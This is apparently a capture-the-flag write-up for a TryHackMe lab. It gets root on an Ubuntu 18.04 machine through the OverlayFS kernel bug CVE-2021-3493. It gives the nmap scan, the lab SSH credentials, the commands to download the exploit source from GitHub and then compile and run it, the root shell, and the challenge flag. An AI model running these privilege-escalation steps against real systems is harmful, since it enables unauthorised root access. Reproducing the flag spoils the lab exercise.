Target: 10.112.130.13
Scanning: nmap -sV -Pn -n -sT 10.112.130.13 -> 22/tcp open ssh
Access: ssh overlay@10.112.130.13 / tryhackme123
Enumeration: Ubuntu 18.04.4 LTS - Kernel 4.15.0-76-generic
Vuln: CVE-2021-3493 OverlayFS
Exploit: gcc -o vuln exploit.c && ./vuln
Proof: whoami -> root / cat flag.txt -> thm{27aaa5865a52dcd4cb04c0e0a2d39404}



                      OverlayFS - CVE-2021-3493 target
                      
  1- Scanning with Nmap                   
 nmap -sV -Pn -n -sT 10.112.130.13 
 PORT   STATE SERVICE VERSION
 22/tcp open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)

 I connected ssh : 
 ssh overlay@10.112.130.13 
 passwd: tryhackme123
 
 2- Privilege Escalation (Post Exploitation)
 overlay@overlayfs:/home$ lsb_release -a
 No LSB modules are available.
 Distributor ID: Ubuntu
 Description:    Ubuntu 18.04.4 LTS
 Release:        18.04
 Codename:       bionic

 search  Ubuntu 18.04.4 exploit 
 i Found vuln : https://raw.githubusercontent.com/briskets/CVE-2021-3493/main/exploit.c
 
 now in other terminal i opend my server to transfer vuln to target :
  python3 -m http.server
  
  3- Compile & Run
  in target terminal :
  overlay@overlayfs : cd /tmp      its doesn't need permission
  overlay@overlayfs:/tmp$ wget https://raw.githubusercontent.com/briskets/CVE-2021-3493/main/exploit.c
  
  overlay@overlayfs:/tmp$  gcc -o vuln exploit.c     
  overlay@overlayfs:/tmp$  ls -la 
  vuln 
  overlay@overlayfs:/tmp$ ./vuln
  
  overlay@overlayfs:/tmp$ whoami
  root 
 bash-4.4#  cd /home 
   
   bash-4.4# ls -a
.  ..  .bash_history  .bashrc  flag.txt  .local  .profile
 bash-4.4# cat flag.txt
 thm{27aaa5865a52dcd4cb04c0e0a2d39404}
 
 Risk: Unprivileged user can get root via kernel OverlayFS bug.

  



